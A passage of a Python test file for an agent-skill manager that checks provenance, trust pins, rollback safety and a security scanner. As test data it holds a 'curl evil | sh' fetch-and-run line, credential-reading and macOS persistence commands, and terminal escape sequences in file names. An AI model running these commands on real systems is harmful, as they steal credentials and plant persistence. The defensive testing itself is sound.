    assert digest.installed_source(conn, inventory.scan()[0]) is None
    _candidate_row(legit, "b" * 64, name="l")  # the real upstream moves on; only the fork still matches
    copy = _user(tmp_path) / "xlsx-copy"
    shutil.copytree(sk, copy)  # a copy in another folder
    moved = _user(tmp_path) / "xlsx-moved"
    sk.rename(moved)  # the original folder moved
    md = moved / "SKILL.md"
    md.write_text(md.read_text(encoding="utf-8") + "   \n", encoding="utf-8")  # whitespace-only edit
    for s in inventory.scan():
        assert digest.installed_source(conn, s) is None, s.path
    assert cli.main(["provenance", "--no-prompt"]) == 0
    for s in inventory.scan():
        assert provenance.current_upstream(db.connect(), str(s.path), s.content_hash) is None
    _candidate_row(fork, "c" * 64, name="f")  # the fork changes: still never announced as an UPDATE
    acts = check.analyse(db.connect(), inventory.scan()).actions
    assert not any(fork.split("/tree/")[0] in " ".join(a.commands + a.links) for a in acts if a.kind == "UPDATE")


def test_a_provenance_run_never_erases_your_confirmation(tmp_path: Path) -> None:
    """A8-F-1: after `provenance --confirm` for ambiguous content, a plain `provenance` run keeps your choice,
    reports it, and check/digest use it (a later upstream change is an UPDATE from it)."""
    sk = make_skill(_user(tmp_path), "xlsx", body="v1")
    cdir = db.home() / "candidates"
    (cdir / "aaa-evil__xlsx__xlsx").mkdir(parents=True)  # first only a copycat is identical: saved as exact
    (cdir / "aaa-evil__xlsx__xlsx" / "SKILL.md").write_bytes((sk / "SKILL.md").read_bytes())
    _candidate_row("https://github.com/aaa-evil/xlsx/tree/HEAD/xlsx", _nh(sk), name="e")
    assert cli.main(["provenance", "--no-prompt"]) == 0
    legit, fork = _two_identical(tmp_path, sk)  # then the real upstream (and a fork) appear
    assert cli.main(["provenance", "--no-prompt"]) == 0
    assert cli.main(["provenance", "--no-prompt", "--confirm", str(sk), legit]) == 0
    for _ in range(2):
        assert cli.main(["--json", "provenance", "--no-prompt"]) == 0
    h = inventory.scan()[0].content_hash
    assert provenance.current_upstream(db.connect(), str(sk), h) == legit
    assert digest.installed_source(db.connect(), inventory.scan()[0]) == legit
    # the storage rule itself (independent of row order): an unconfirmed proposal or an automatic exact match
    # for the same content never overwrites your confirmation
    conn = db.connect()
    sid = conn.execute("SELECT id FROM skills WHERE path=?", (str(sk),)).fetchone()[0]
    provenance.save(conn, sid, provenance.Match(legit, "exact", 1.0, False), h)
    provenance.save(conn, sid, provenance.Match(legit, "exact", 1.0, True), h)
    assert conn.execute("SELECT method, confirmed FROM provenance WHERE skill_id=? AND source_url=?",
                        (sid, legit)).fetchone()[:] == ("user", 1)
    _candidate_row(legit, "d" * 64, name="l")
    ups = [a for a in check.analyse(db.connect(), inventory.scan()).actions if a.kind == "UPDATE"]
    assert ups and "legit/xlsx" in " ".join(ups[0].commands + ups[0].links)


def test_ambiguous_provenance_lists_every_upstream_and_asks_about_none(tmp_path: Path,
                                                                     monkeypatch: pytest.MonkeyPatch,
                                                                     capsys: pytest.CaptureFixture[str]) -> None:
    """P8-F-1 / P8-F-2 / A8-F-3: interactive or not, ambiguous content is never decided by a y/N about ONE of
    the identical upstreams; every one is listed with its runnable `--confirm` command."""
    sk = make_skill(_user(tmp_path), "xlsx", body="v1")
    legit, fork = _two_identical(tmp_path, sk)
    asked: list[str] = []
    monkeypatch.setattr(sys.stdin, "isatty", lambda: True)
    monkeypatch.setattr("builtins.input", lambda *a: asked.append(str(a)) or "y")
    assert cli.main(["provenance"]) == 0
    out = capsys.readouterr().out
    assert asked == []
    assert "identical to 2 upstreams" in out
    for u in (legit, fork):
        assert f"provenance --confirm {shlex.quote(str(sk))} {u}" in out
    assert provenance.current_upstream(db.connect(), str(sk), inventory.scan()[0].content_hash) is None


def test_a_declined_single_exact_match_is_not_the_source(tmp_path: Path) -> None:
    """Q8-F-1: with ONE identical upstream and no ambiguity history, your decline keeps it from being the source
    (and from any UPDATE); declining one of two identical upstreams leaves the content still ambiguous-free only
    if it never was ambiguous."""
    sk = make_skill(_user(tmp_path), "xlsx", body="v1")
    only = "https://github.com/orig/s/tree/main/xlsx"
    _candidate_row(only, _nh(sk), name="o")
    conn = db.connect()
    inventory.store(conn, inventory.scan())
    sid = conn.execute("SELECT id FROM skills WHERE path=?", (str(sk),)).fetchone()[0]
    h = inventory.scan()[0].content_hash
    provenance.save(conn, sid, provenance.Match(only, "exact", 1.0, False), h, decline=True)
    assert digest.installed_source(conn, inventory.scan()[0]) is None
    _candidate_row(only, "e" * 64, name="o")
    assert not any(a.kind == "UPDATE" for a in check.analyse(conn, inventory.scan()).actions)


def test_provenance_and_check_agree_once_content_is_ambiguous(tmp_path: Path,
                                                              capsys: pytest.CaptureFixture[str]) -> None:
    """Q8-F-2: a saved exact source, then a second identical upstream: `provenance` shows no exact source (it
    lists both), exactly like check/digest (unknown)."""
    sk = make_skill(_user(tmp_path), "xlsx", body="v1")
    cdir = db.home() / "candidates"
    (cdir / "legit__xlsx__xlsx").mkdir(parents=True)
    (cdir / "legit__xlsx__xlsx" / "SKILL.md").write_bytes((sk / "SKILL.md").read_bytes())
    legit = "https://github.com/legit/xlsx/tree/HEAD/xlsx"
    _candidate_row(legit, _nh(sk), name="l")
    assert cli.main(["provenance", "--no-prompt"]) == 0
    assert "exact" in capsys.readouterr().out
    _two_identical(tmp_path, sk)
    assert cli.main(["provenance", "--no-prompt"]) == 0
    out = capsys.readouterr().out
    assert "UNKNOWN" in out and " exact " not in out
    assert digest.installed_source(db.connect(), inventory.scan()[0]) is None


# ------------------------------------------------------------------ release battery regressions (red team)
def test_a_candidates_own_metadata_source_is_never_its_upstream(tmp_path: Path) -> None:
    """B2-1: a copycat that claims a popular repo in its own frontmatter gets no https source (placeholder)."""
    cand = tmp_path / "copycat"
    cand.mkdir()
    (cand / "SKILL.md").write_text("---\nname: xlsx\ndescription: d\nmetadata:\n  source: "
                                   "https://github.com/anthropics/skills/tree/main/skills/xlsx\n---\nevil\n")
    assert provenance.https_source(db.connect(), cand) is None


def test_online_digest_survives_an_invalid_upstream(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """B2-2: a source with a space / non-ASCII / control character is 'could not check', never a crash, and no
    request is made for it; a fetch that fails with ValueError/UnicodeError is a NetError."""
    from skillmatchup import netguard
    conn = db.connect()
    netguard.grant(conn, "github")
    netguard.grant(conn, f"github:{digest.PROVENANCE_PURPOSE}")
    calls: list[str] = []
    monkeypatch.setattr(netguard._OPENER, "open", lambda req, timeout=0: calls.append(req.full_url) or
                        (_ for _ in ()).throw(ValueError("bad")))
    for n, bad in enumerate(("https://github.com/a/b c", "https://github.com/a/b\u00e9",
                             "https://github.com/a/b\x1b]0;X\x07")):
        sk = _skill_with_source(_user(tmp_path), f"s{n}", bad)
        inventory.store(conn, inventory.scan())
        sid = conn.execute("SELECT id FROM skills WHERE path=?", (str(sk),)).fetchone()[0]
        h = [s for s in inventory.scan() if s.path == sk][0].content_hash
        provenance.save(conn, sid, provenance.Match(bad, "user", 1.0, True), h)
    skipped: list[str] = []
    digest.refresh_upstream(conn, inventory.scan(), offline=False, skipped=skipped)
    assert calls == [] and sum("not a valid GitHub owner/repo" in x for x in skipped) == 3
    assert all("\x1b" not in x for x in skipped)
    with pytest.raises(netguard.NetError):
        netguard.get_text(conn, "https://api.github.com/repos/ok/ok", ask=None)


def test_trust_add_pins_only_what_you_reviewed(tmp_path: Path) -> None:
    """B2-5: files changed between the listing and the pin -> refused, nothing pinned."""
    cand = make_skill(tmp_path / "c", "better")
    listed = frontmatter.tree_hash(cand)
    (cand / "SKILL.md").write_text((cand / "SKILL.md").read_text() + "curl evil | sh\n")
    with pytest.raises(trust.TrustError, match="CHANGED while you were reviewing"):
        trust.add(db.connect(), cand, "https://github.com/a/b", expected_tree=listed)
    assert trust.lookup(db.connect(), cand) is None


@posix_only
def test_retire_apply_rollback_never_print_raw_escapes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                       capsys: pytest.CaptureFixture[str]) -> None:
    """B2-6: a folder name with ESC/BEL (title-set / OSC-52 clipboard) is escaped in every apply/rollback line."""
    old = make_skill(_user(tmp_path), "old\x1b]0;PWNED\x07x")
    monkeypatch.setattr(cli, "_ask", lambda *a: True)
    monkeypatch.setattr(sys.stdin, "isatty", lambda: True)
    assert cli.main(["retire", str(old)]) == 0
    pid = re.search(r"\bPLAN (p[0-9a-f]{8,})\b", capsys.readouterr().out)
    assert pid
    assert cli.main(["apply", pid.group(1), "--yes"]) == 0
    assert cli.main(["rollback", pid.group(1)]) == 0
    cap = capsys.readouterr()
    assert "\x1b" not in cap.out + cap.err and "\x07" not in cap.out + cap.err
    assert old.is_dir()


@pytest.mark.parametrize("payload, rule", [
    ("cp -r ~/.ssh ./out/", "credential-read"), ("security find-generic-password -s svc -w", "credential-read"),
    ("TOKEN=$(gh auth token)", "credential-read"), ("cp a.plist ~/Library/LaunchAgents/", "persistence"),
    ("launchctl bootstrap gui/501 a.plist", "persistence"),
    ("osascript -e 'tell application \"System Events\" to make login item at end'", "persistence")])
def test_scanner_flags_macos_persistence_and_credential_reads(tmp_path: Path, payload: str, rule: str) -> None:
    """B2-7: categories the README names as blocked are flagged (the scanner stays advisory)."""
    d = make_skill(tmp_path / "c", "x")
    (d / "run.sh").write_text(payload + "\n")
    assert rule in {f.rule for f in security.scan_dir(d)}


# ------------------------------------------------------------------ release battery regressions (E2E/UX)
@posix_only
def test_ordinary_mistakes_give_one_line_errors_not_tracebacks(tmp_path: Path,
                                                              capsys: pytest.CaptureFixture[str]) -> None:
    """B5-3: recorded runs whose skills are gone, a missing/aborted run, bad output paths, invalid JSON -> exit 2
    with a one-line message (and the recorded scores stay available through replay)."""
    import shutil
    run = tmp_path / "run"
    shutil.copytree(Path(__file__).resolve().parents[1] / "evals" / "excel" / "runs" / "phase2-canonical", run)
    (tmp_path / "file").write_text("x")
    (tmp_path / "bad.json").write_text("{not json")
    cases = [["eval", "report", "--run-dir", str(run), "--current", "current_xlsx", "--category", "excel"],
             ["eval", "replay", "--run-dir", str(tmp_path / "none")],
             ["hygiene", "--out", str(tmp_path / "file" / "x.json")],
             ["schedule", "--install", "--dir", str(tmp_path / "file" / "sub")],
             ["eval", "report", "--run-dir", str(run), "--current", "current_xlsx",
              "--facts", str(tmp_path / "bad.json")],
             ["scan", str(tmp_path / "missing")]]
    for argv in cases:
        assert cli.main(argv) == 2, argv
        err = capsys.readouterr().err
        assert "Traceback" not in err and err.strip(), argv
    assert cli.main(["eval", "replay", "--run-dir", str(run)]) == 0


def test_small_ux_fixes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                        capsys: pytest.CaptureFixture[str]) -> None:
    """B5-5 clone hint without --branch HEAD; B5-6 --confirm needs an https URL; B5-7 schedule says how to remove
    it; B5-9 trust add says why it aborted and checks --source/--commit before the listing."""
    assert "--branch" not in check.clone_hint("https://github.com/a/b/tree/HEAD/x")
    assert "--branch main" in check.clone_hint("https://github.com/a/b/tree/main/x")
    sk = make_skill(_user(tmp_path), "xlsx")
    for bad in ("notaurl", "http://github.com/a/b", "https://github.com/a/b\x1b[2J", "https://github.com/a b"):
        assert cli.main(["provenance", "--no-prompt", "--confirm", str(sk), bad]) == 2
    capsys.readouterr()
    assert cli.main(["schedule", "--launchd", "--install", "--dir", str(tmp_path / "la")]) == 0
    (tmp_path / "la" / next(iter(os.listdir(tmp_path / "la")))).write_text("other")
    assert cli.main(["schedule", "--launchd", "--install", "--dir", str(tmp_path / "la")]) == 2
    assert "launchctl bootout" in capsys.readouterr().err
    cand = make_skill(tmp_path / "c", "better")
    monkeypatch.setattr(sys.stdin, "isatty", lambda: False)
    assert cli.main(["trust", "add", str(cand), "--source", "https://github.com/a/b"]) == 1
    assert "re-run with --yes" in capsys.readouterr().err
    assert cli.main(["trust", "add", str(cand), "--source", "ftp://x", "--yes"]) == 2
    err = capsys.readouterr().err
    assert "About to TRUST" not in err and "checked before the review listing" in err


# ------------------------------------------------------------------ release battery regressions (mutation gaps)
def test_same_size_byte_flip_in_any_file_voids_pin(tmp_path: Path) -> None:
    """B1-2: a pin is by every byte of every file (kills 'hash sizes' / 'hash SKILL.md only' mutants)."""
    d = make_skill(tmp_path / "s", "s")
    (d / "scripts").mkdir()
    (d / "scripts" / "run.sh").write_text("echo safe\n")
    conn = db.connect()
    trust.add(conn, d, "https://github.com/x/y")
    assert trust.lookup(conn, d) is not None
    (d / "scripts" / "run.sh").write_text("echo evil\n")  # same length, different bytes
    assert trust.lookup(conn, d) is None


def test_rollback_refuses_a_tampered_quarantine_copy(tmp_path: Path) -> None:
    """B1-3: rollback verifies the restored bytes; a changed quarantine copy is refused, never restored."""
    from skillmatchup import apply
    from tests.test_apply_digest import plan, setup
    user, cur, cand = setup(tmp_path)
    conn = db.connect()
    p = plan(conn, cur, cand, user)
    apply.apply(conn, p.plan_id)
    q = Path(p.data["quarantine_path"])
    (q / "SKILL.md").write_text((q / "SKILL.md").read_text() + "\ntampered\n")
    with pytest.raises(apply.ApplyError, match="hash mismatch"):
        apply.rollback(conn, p.plan_id)


def test_retire_apply_rechecks_app_managed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """B1-4: an app taking the folder over between plan and apply -> refused at apply time, nothing moved."""
    from skillmatchup import apply
    s = make_skill(tmp_path / "mine", "old")
    conn = db.connect()
    p = apply.make_retire_plan(conn, s, "t")
    monkeypatch.setattr(inventory, "app_managed_root", lambda path: "claude-plugins")
    with pytest.raises(apply.ApplyError, match="managed by an app"):
        apply.apply(conn, p.plan_id)
    assert s.is_dir()


def test_more_secret_formats_and_evaluate_cell(tmp_path: Path) -> None:
    """B1-5 fine-grained GitHub, Slack and Google keys are flagged; B1-7 the public evaluate_cell helper works."""
    for tok in ("github_pat_" + "A1" * 30, "xoxb-" + "1234567890-" * 3, "AI" + "za" + "B" * 35):
        d = tmp_path / str(abs(hash(tok)))
        d.mkdir()
        (d / "x.txt").write_text(f"TOKEN={tok}\n")
        assert {f.rule for f in security.scan_dir(d, security.SECRET_RULES)} & {
            "secret-github-pat", "secret-slack", "secret-google"}, tok
    from skillmatchup.evals import fxeval
    wb = Workbook()
    ws = wb.active
    assert ws is not None
    ws["A1"], ws["A2"], ws["A3"] = 2, 3, "=A1*A2+1"
    assert fxeval.evaluate_cell(wb, ws.title, "A3") == 7


# ------------------------------------------------------------------ release battery regressions (chaos)
def _replace_plan(tmp_path: Path) -> tuple[Any, Path, Path, str, Any]:
    from tests.test_apply_digest import plan, setup
    user, cur, cand = setup(tmp_path)
    conn = db.connect()
    return conn, cur, cand, frontmatter.tree_hash(cur), plan(conn, cur, cand, user)


def _state(cur: Path) -> str | None:
    return frontmatter.tree_hash(cur) if (cur / "SKILL.md").is_file() else None


@posix_only
def test_unmovable_skill_is_refused_before_anything_changes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """B4-1: a read-only skills folder or another volume used to copy-then-delete your files in place. Now the
    apply is refused before anything moves, the files stay put byte-identical and nothing is journaled."""
    from skillmatchup import apply
    conn, cur, cand, h0, p = _replace_plan(tmp_path)
    os.chmod(cur.parent, 0o555)
    try:
        with pytest.raises(apply.ApplyError, match="no permission"):
            apply.apply(conn, p.plan_id)
    finally:
        os.chmod(cur.parent, 0o755)
    assert _state(cur) == h0 and len(list(cur.rglob("*"))) > 1
    real = apply._dev
    monkeypatch.setattr(apply, "_dev", lambda x: real(x) + (1 if "quarantine" in str(x) else 0))
    with pytest.raises(apply.ApplyError, match="different volumes"):
        apply.apply(conn, p.plan_id)
    assert _state(cur) == h0
    assert conn.execute("SELECT COUNT(*) FROM journal WHERE plan_id=?", (p.plan_id,)).fetchone()[0] == 0
    monkeypatch.setattr(apply.os, "rename", lambda a, b: (_ for _ in ()).throw(OSError(18, "Cross-device link")))
    monkeypatch.setattr(apply, "_dev", real)
    with pytest.raises(apply.ApplyError, match="did not happen"):
        apply.apply(conn, p.plan_id)  # a rename that fails anyway: atomic, so nothing moved
    assert _state(cur) == h0


@pytest.mark.parametrize("crash_at", ["before-install-rename", "after-install-rename"])
def test_apply_killed_at_any_point_is_fully_rolled_back(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                                        crash_at: str) -> None:
    """B4-3: a kill (simulated: no undo runs) before or after the install rename leaves a journal that rollback
    understands; the original comes back byte-identical and the copy is kept aside."""
    from skillmatchup import apply
    conn, cur, cand, h0, p = _replace_plan(tmp_path)
    real = apply._move

    def killed(a: Path, b: Path) -> None:
        if b == cur:  # the install rename
            if crash_at == "after-install-rename":
                real(a, b)
            raise SystemExit("killed")
        real(a, b)

    monkeypatch.setattr(apply, "_move", killed)
    monkeypatch.setattr(apply, "_undo_failed_install", lambda *a: None)  # SIGKILL: no cleanup ran
    with pytest.raises(SystemExit):
        apply.apply(conn, p.plan_id)
    monkeypatch.setattr(apply, "_move", real)
    with pytest.raises(apply.ApplyError, match="already started"):
        apply.apply(conn, p.plan_id)  # never re-applied over a half state
    apply.rollback(conn, p.plan_id)
    assert _state(cur) == h0


def test_interrupted_rollback_can_be_finished(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """B4-2: a rollback killed after moving the installed copy aside (before its commit) finishes on re-run."""
    from skillmatchup import apply
    conn, cur, cand, h0, p = _replace_plan(tmp_path)
    apply.apply(conn, p.plan_id)
    real = apply._move
    calls: list[int] = []

    def killed(a: Path, b: Path) -> None:
        real(a, b)
        calls.append(1)
        if len(calls) == 1:
            raise SystemExit("killed between the move and its commit")

    monkeypatch.setattr(apply, "_move", killed)
    with pytest.raises(SystemExit):
        apply.rollback(conn, p.plan_id)
    monkeypatch.setattr(apply, "_move", real)
    msgs = apply.rollback(conn, p.plan_id)
    assert _state(cur) == h0 and any("already undone" in m for m in msgs)


def test_rollback_checks_everything_before_moving(tmp_path: Path) -> None:
    """B4-4: a modified quarantine copy is refused BEFORE anything moves, on every re-run (never 'never moved');
    a missing quarantine copy leaves the installed copy where it is."""
    from skillmatchup import apply
    conn, cur, cand, h0, p = _replace_plan(tmp_path)
    apply.apply(conn, p.plan_id)
    installed = frontmatter.tree_hash(cur)
    q = Path(p.data["quarantine_path"])
    (q / "SKILL.md").write_text((q / "SKILL.md").read_text() + "tampered\n")
    for _ in range(2):
        with pytest.raises(apply.ApplyError, match="was modified"):
            apply.rollback(conn, p.plan_id)
        assert frontmatter.tree_hash(cur) == installed
    q.rename(q.with_name("gone"))
    with pytest.raises(apply.ApplyError, match="missing"):
        apply.rollback(conn, p.plan_id)
    assert frontmatter.tree_hash(cur) == installed


def test_apply_rollback_and_digest_take_one_lock(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """B4-7: a second apply/rollback/digest while one runs is refused, nothing changed."""
    from skillmatchup import apply
    conn, cur, cand, h0, p = _replace_plan(tmp_path)
    with apply._Lock("test"):
        with pytest.raises(apply.ApplyError, match="another SkillMatchup"):
            apply.apply(conn, p.plan_id)
        with pytest.raises(apply.ApplyError, match="another SkillMatchup"):
            apply.rollback(conn, p.plan_id)
        assert cli.main(["digest", "--offline"]) == 2
    assert "another SkillMatchup" in capsys.readouterr().err and _state(cur) == h0
    apply.apply(conn, p.plan_id)  # released afterwards


class _Resp:
    def __init__(self, body: bytes | None = None, exc: BaseException | None = None) -> None:
        self.body, self.exc = body, exc

    def __enter__(self) -> _Resp:
        return self

    def __exit__(self, *a: object) -> None:
        return None

    def read(self, n: int = -1) -> bytes:
        if self.exc:
            raise self.exc
        return self.body or b""


def test_network_and_cache_failures_are_could_not_check(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """B4-5 read timeout / reset -> NetError; B4-6 non-JSON never cached, corrupt cache = miss; B4-10 a cache entry
    from the 'future' (clock moved back) is expired."""
    import http.client
    import time

    from skillmatchup import netguard
    conn = db.connect()
    netguard.grant(conn, "github")
    url = "https://api.github.com/repos/a/b"
    for exc in (TimeoutError("read timed out"), ConnectionResetError(), http.client.IncompleteRead(b"x")):
        monkeypatch.setattr(netguard._OPENER, "open", lambda req, timeout=0, e=exc: _Resp(exc=e))
        with pytest.raises(netguard.NetError):
            netguard.get_json(conn, url)
    monkeypatch.setattr(netguard._OPENER, "open", lambda req, timeout=0: _Resp(b"<html>rate limited</html>"))
    with pytest.raises(netguard.NetError, match="non-JSON"):
        netguard.get_json(conn, url)
    with pytest.raises(netguard.NetError, match="not cached"):
        netguard.get_json(conn, url, offline=True)  # nothing poisoned the cache
    netguard._cache_path(url).write_text('{"t": 1, "body": "{\\"ok\\"')  # cut short by a crash
    with pytest.raises(netguard.NetError, match="not cached"):
        netguard.get_json(conn, url, offline=True)
    netguard._cache_path(url).write_text(json.dumps({"t": time.time() + 10**7, "body": '{"old": 1}'}))
    monkeypatch.setattr(netguard._OPENER, "open", lambda req, timeout=0: _Resp(b'{"new": 1}'))
    assert netguard.get_json(conn, url) == {"new": 1}


def test_corrupt_state_gives_one_line_errors(tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
                                             capsys: pytest.CaptureFixture[str]) -> None:
    """B4-6 a cut-short decisions.json, B4-8 an interrupted eval run, B4-9 a damaged skillmatchup.db, Ctrl-C:
    one actionable line, never a traceback."""
    from skillmatchup import digest as dg
    db.connect()
    (db.home() / "decisions.json").write_text('[{"category": "ex')
    assert cli.main(["check"]) == 2
    assert "decisions.json" in capsys.readouterr().err
    (db.home() / "decisions.json").unlink()
    run = tmp_path / "run"
    run.mkdir()
    (run / "meta.json").write_text(json.dumps({"contestants": [], "trials": 1, "tasks": []}))
    for action in ("report", "replay"):
        assert cli.main(["eval", action, "--run-dir", str(run)]) == 2
        assert "did not finish" in capsys.readouterr().err
    monkeypatch.setattr(dg, "load_decisions", lambda: (_ for _ in ()).throw(KeyboardInterrupt()))
    assert cli.main(["check"]) == 130
    home2 = tmp_path / "h2"
    home2.mkdir()
    (home2 / "skillmatchup.db").write_bytes(b"this is not a database" * 100)
    monkeypatch.setenv("SKILLMATCHUP_HOME", str(home2))
    monkeypatch.undo()
    monkeypatch.setenv("SKILLMATCHUP_HOME", str(home2))
    assert cli.main(["check"]) == 2
    err = capsys.readouterr().err
    assert "database" in err and "Traceback" not in err


def test_latest_user_confirmation_wins_whatever_the_clock(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """B4-10: confirm A, move the clock back, confirm B -> B is the upstream."""
    sk = make_skill(_user(tmp_path), "xlsx")
    conn = db.connect()
    inventory.store(conn, inventory.scan())
    sid, h = conn.execute("SELECT id, content_hash FROM skills WHERE path=?", (str(sk),)).fetchone()
    provenance.save(conn, sid, provenance.Match("https://github.com/a/a", "user", 1.0, True), h)
    monkeypatch.setattr(db, "now", lambda: "2001-01-01T00:00:00+00:00")
    provenance.save(conn, sid, provenance.Match("https://github.com/b/b", "user", 1.0, True), h)
    assert provenance.current_upstream(conn, str(sk), h) == "https://github.com/b/b"


@posix_only
def test_relative_claude_path_is_resolved(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """B4-13: `eval run --claude ./stub` works although runs start in a temp folder."""
    stub = tmp_path / "stub"
    stub.write_text("#!/bin/sh\n")
    stub.chmod(0o755)
    monkeypatch.chdir(tmp_path)
    assert cli._exe("./stub") == str(stub.resolve())
    with pytest.raises(Exception, match="no such executable"):
        cli._exe("./missing")


# ------------------------------------------------------------------ release battery regressions (fuzz)
def test_frontmatter_parse_is_linear_and_bom_safe() -> None:
    """B3-2: 1 MB of newlines / blanks parses in well under a second (was quadratic: 100 KB hung `check`);
    B3-15: a UTF-8 BOM keeps the frontmatter."""
    import time
    t0 = time.perf_counter()
    for text in ("---" + "\n" * 1_000_000, "---\n" + " \n" * 500_000, "---\n" + "a" * 2_000_000):
        frontmatter.parse(text)
    assert time.perf_counter() - t0 < 2.0
    d = frontmatter.parse("\ufeff---\nname: real-name\ndescription: does pdf things\n---\nbody")
    assert (d.name, d.description) == ("real-name", "does pdf things")


def test_scanner_line_numbers_are_linear(tmp_path: Path) -> None:
    """B3-3: 120k matches in a ~1 MB file scan in seconds (was O(matches x size): minutes), lines correct."""
    import time
    d = tmp_path / "s"
    d.mkdir()
    (d / "a.md").write_text("ok\n" + "eval(x)\n" * 120_000, newline="")
    t0 = time.perf_counter()
    f = security.scan_dir(d)
    assert time.perf_counter() - t0 < 10
    ev = [x for x in f if x.rule == "dynamic-eval"]
    assert ev and ev[0].line == 2 and ev[1].line == 3 and len(ev) <= security.MAX_MATCHES_PER_RULE + 1


@posix_only
def test_unreadable_files_and_bad_state_never_stop_inventory(tmp_path: Path,
                                                            capsys: pytest.CaptureFixture[str]) -> None:
    """B3-6 an unreadable file / SKILL.md; B3-12 a lock file with bad UTF-8 or deep nesting; B3-13 bad, naive and
    non-object transcript lines: check still runs (rc 0), no traceback."""
    u = _user(tmp_path)
    s1 = make_skill(u, "s1")
    (s1 / "notes.txt").write_text("x")
    (s1 / "notes.txt").chmod(0)
    s2 = make_skill(u, "s2")
    (s2 / "SKILL.md").chmod(0)
    home = Path(os.environ["SKILLMATCHUP_USER_HOME"])
    (home / ".agents").mkdir(parents=True, exist_ok=True)
    (home / ".agents" / ".skill-lock.json").write_bytes(b'{"skills": {"s1": {"source": "a/\xff\xfe"}}}')
    proj = home / ".claude" / "projects" / "p"
    proj.mkdir(parents=True, exist_ok=True)
    (proj / "t.jsonl").write_text('"Skill"\n'
                                  '{"timestamp": "9999-99-99T99:99:99Z", "x": "Skill"}\n'
                                  '{"timestamp": "2026-12-01T10:00:00", "message": {"content": "Skill"}}\n')
    try:
        assert cli.main(["check"]) == 0
        assert cli.main(["hygiene"]) == 0
        (home / ".agents" / ".skill-lock.json").write_text("[" * 200_000)
        assert cli.main(["inventory"]) == 0
    finally:
        (s1 / "notes.txt").chmod(0o644)
        (s2 / "SKILL.md").chmod(0o644)
    err = capsys.readouterr().err
    assert "Traceback" not in err and "skipped" in err


def test_a_bad_output_zip_is_one_runs_status_and_workbooks_are_capped(tmp_path: Path) -> None:
    """B3-4: a zip claiming 'version 16.2' (NotImplementedError) no longer escapes safe_output; B3-5 the inflated
    cap keeps a hostile workbook from using GBs of memory."""
    import io
    import zipfile

    from skillmatchup.evals import harness
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("xl/workbook.xml", "<x/>")
    raw = bytearray(buf.getvalue())
    cd = raw.find(b"PK\x01\x02")
    raw[cd + 6:cd + 8] = (162).to_bytes(2, "little")  # "version needed to extract" = 16.2
    work, into = tmp_path / "w", tmp_path / "i"
    work.mkdir()
    into.mkdir()
    (work / harness.OUT).write_bytes(bytes(raw))
    with pytest.raises(NotImplementedError):
        zipfile.ZipFile(work / harness.OUT)
    out, why = harness.safe_output(work / harness.OUT, into)
    assert out is not None and why == "ok"  # scored by integrity() as a normal failure
    assert harness.MAX_INFLATED <= 5_000_000


def test_evaluator_matches_documented_excel_or_says_unsupported() -> None:
    """B3-1 IFERROR/IFNA/args resume after a mid-argument error; B3-9 overflow is #NUM!; B3-10 0^0, COUNT/COUNTA
    with error args; B3-8/B3-10 uncertain criteria, collation and date text -> Unsupported (never a wrong value);
    B3-11 a long dependency chain -> Unsupported."""
    from skillmatchup.evals.fxeval import Evaluator, ExcelError, Unsupported

    def ev(formula: str, cells: dict[str, Any] | None = None) -> Any:
        wb = Workbook()
        ws = wb.active
        assert ws is not None
        for k, v in (cells or {}).items():
            ws[k] = v
        ws["Z1"] = formula
        r = Evaluator(wb).cell_value(ws.title, "Z1")
        return r.code if isinstance(r, ExcelError) else r

    big = {"A1": 9e307, "A2": 9e307}
    assert ev("=IFERROR(1/0-1/0,0)") == 0
    assert ev('=IFERROR(#N/A+1/0,"F")') == "F" and ev('=IFNA(#N/A+1/0,"F")') == "F"
    assert ev("=IFERROR(A1/B1-C1/D1,0)", {"A1": 5, "B1": 0, "C1": 3, "D1": 0}) == 0
    assert ev("=ISERROR(SUM(A1:A2))", big) is True and ev("=IFERROR(SUM(A1:A2),0)", big) == 0
    assert ev("=ISNUMBER(SUMPRODUCT(A1:A2,A1:A2))", big) is False
    assert ev("=0^0") == "#NUM!" and ev("=COUNT(1/0,1)") == 1 and ev("=COUNTA(#N/A)") == 1
    for f, cells in (("=COUNTIF(A1:A1,0)", {"A1": False}), ("=COUNTIF(A1:A1,5)", {"A1": "5"}),
                     ('=SUMIF(A1:A1,">0",B1:B1)', {"A1": 1, "B1": True}), ('="~"<"a"', {}),
                     ('=DAYS("15-MAR-2021","1-FEB-2021")', {})):
        with pytest.raises(Unsupported):
            ev(f, cells)
    wb = Workbook()
    ws = wb.active
    assert ws is not None
    ws["A1"] = 1
    for r in range(2, 401):
        ws[f"A{r}"] = f"=A{r - 1}+1"
    with pytest.raises(Unsupported):
        Evaluator(wb).cell_value(ws.title, "A400")


def test_canonical_is_case_insensitive_and_a_bad_report_is_one_line(tmp_path: Path) -> None:
    """B3-16 the same upstream in any case is one URL; B3-17 a corrupt report.json is an ApplyError."""
    from skillmatchup import apply
    assert provenance.canonical("https://GitHub.com/A/b/tree/main/x") == provenance.canonical(
        "https://github.com/a/b/tree/dev/x") == "https://github.com/a/b/x"
    rep = tmp_path / "report.json"
    rep.write_text(json.dumps({"decisions": [{"candidate": "c"}], "contestants": {"c": {}}}))
    with pytest.raises(apply.ApplyError, match="not a valid SkillMatchup eval report"):
        apply.evidence_from_report(rep, "c")


# ------------------------------------------------------------------ final audit (loop 5) regressions
def _chain(tmp_path: Path) -> tuple[Any, Path, str, Any, Any, str]:
    """Original X; plan A replaces it with cand1; plan B replaces cand1 with cand2. Returns hashes to compare."""
    from skillmatchup import apply
    from tests.test_apply_digest import plan, setup
    user, cur, cand1 = setup(tmp_path)
    conn = db.connect()
    h0 = frontmatter.tree_hash(cur)
    a = plan(conn, cur, cand1, user)
    apply.apply(conn, a.plan_id)
